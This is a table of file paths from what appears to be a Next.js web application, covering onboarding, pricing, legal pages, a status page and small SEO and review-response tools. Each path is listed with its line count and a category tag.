| app/onboarding/\_components/use-onboarding-terminal.ts                                                                       |    51 | DATA |
| app/onboarding/\_components/welcome-screen.tsx                                                                               |   119 | DATA |
| app/onboarding/constants.ts                                                                                                  |    59 | DATA |
| app/onboarding/onboarding-client.tsx                                                                                         |   226 | DATA |
| app/onboarding/page.tsx                                                                                                      |    45 | DATA |
| app/onboarding/types.ts                                                                                                      |    56 | DATA |
| app/page.tsx                                                                                                                 |   107 | API  |
| app/preview/design/\_components/preview-options.ts                                                                           |    46 | PUB  |
| app/preview/design/\_components/scaled-frame.tsx                                                                             |    41 | PUB  |
| app/preview/design/\_components/theme-preview.tsx                                                                            |    90 | PUB  |
| app/preview/design/kit/\_components/kit-interactions.tsx                                                                     |    44 | PUB  |
| app/preview/design/kit/page.tsx                                                                                              |   122 | PUB  |
| app/preview/design/page.tsx                                                                                                  |    16 | PUB  |
| app/pricing/\_components/pricing-content/compare-cell-view.tsx                                                               |    21 | PUB  |
| app/pricing/\_components/pricing-content/comparison-table.tsx                                                                |    98 | PUB  |
| app/pricing/\_components/pricing-content/feature-list.tsx                                                                    |    44 | PUB  |
| app/pricing/\_components/pricing-content/highlights.ts                                                                       |    32 | PUB  |
| app/pricing/\_components/pricing-content/interval-toggle.tsx                                                                 |    41 | PUB  |
| app/pricing/\_components/pricing-content/pricing-content-shared.tsx                                                          |    40 | PUB  |
| app/pricing/\_components/pricing-content/pro-plan-card.tsx                                                                   |   150 | PUB  |
| app/pricing/\_components/pricing-content/simple-plan-card.tsx                                                                |    39 | PUB  |
| app/pricing/page.tsx                                                                                                         |   113 | PUB  |
| app/pricing/pricing-content.tsx                                                                                              |   278 | PUB  |
| app/privacy/page.tsx                                                                                                         |    30 | PUB  |
| app/privacy/privacy-content.tsx                                                                                              |   179 | PUB  |
| app/providers.tsx                                                                                                            |    45 | API  |
| app/reset-password/page.tsx                                                                                                  |    21 | PUB  |
| app/robots.ts                                                                                                                |    22 | API  |
| app/signup/page.tsx                                                                                                          |    21 | PUB  |
| app/sitemap.ts                                                                                                               |   183 | API  |
| app/status/\_components/service-row.tsx                                                                                      |   134 | PUB  |
| app/status/page.tsx                                                                                                          |    30 | PUB  |
| app/status/status-content.tsx                                                                                                |   299 | PUB  |
| app/terms/page.tsx                                                                                                           |    30 | PUB  |
| app/terms/terms-content.tsx                                                                                                  |   187 | PUB  |
| app/tools/gbp-audit/page.tsx                                                                                                 |   107 | PUB  |
| app/tools/page.tsx                                                                                                           |   159 | PUB  |
| app/tools/review-generator/\_components/generated-responses.tsx                                                              |   101 | PUB  |
| app/tools/review-generator/\_components/keyword-map.ts                                                                       |   141 | PUB  |
| app/tools/review-generator/\_components/page-variants.ts                                                                     |     5 | PUB  |
| app/tools/review-generator/\_components/response-templates.ts                                                                |   239 | PUB  |
| app/tools/review-generator/\_components/review-generator-cta-card.tsx                                                        |    45 | PUB  |
| app/tools/review-generator/\_components/review-generator-hero.tsx                                                            |    22 | PUB  |
| app/tools/review-generator/\_components/review-generator-input-form.tsx                                                      |   124 | PUB  |
| app/tools/review-generator/\_components/review-generator-trust-signals.tsx                                                   |    30 | PUB  |
| app/tools/review-generator/\_components/star-rating.tsx                                                                      |    56 | PUB  |
| app/tools/review-generator/\_components/tone-selector.tsx                                                                    |    44 | PUB  |
| app/tools/review-generator/\_components/types.ts                                                                             |    18 | PUB  |
| app/tools/review-generator/page.tsx                                                                                          |    97 | PUB  |
| app/tools/review-generator/review-generator-client.tsx                                                                       |   135 | PUB  |
| app/tools/seo-checklist/\_components/category-card.tsx                                                                       |   133 | PUB  |
| app/tools/seo-checklist/\_components/checklist-categories.ts                                                                 |    42 | PUB  |
| app/tools/seo-checklist/\_components/checklist-item.tsx                                                                      |    95 | PUB  |
| app/tools/seo-checklist/\_components/generate-checklist-pdf.ts                                                               |   127 | PUB  |
| app/tools/seo-checklist/\_components/progress-card.tsx                                                                       |    81 | PUB  |
| app/tools/seo-checklist/\_components/reset-confirm-modal.tsx                                                                 |    62 | PUB  |
| app/tools/seo-checklist/\_components/seo-checklist-cta-card.tsx                                                              |    45 | PUB  |
| app/tools/seo-checklist/\_components/seo-checklist-hero.tsx                                                                  |    28 | PUB  |
| app/tools/seo-checklist/\_components/types.ts                                                                                |     3 | PUB  |
| app/tools/seo-checklist/\_components/use-checklist-storage.ts                                                                |    32 | PUB  |
| app/tools/seo-checklist/page.tsx                                                                                             |    71 | PUB  |
| app/tools/seo-checklist/seo-checklist-client.tsx                                                                             |   137 | PUB  |
| instrumentation-client.ts                                                                                                    |     4 | API  |
| instrumentation-node.ts                                                                                                      |    61 | API  |
| instrumentation.ts                                                                                                           |     5 | API  |
| middleware.ts                                                                                                                |    20 | API  |
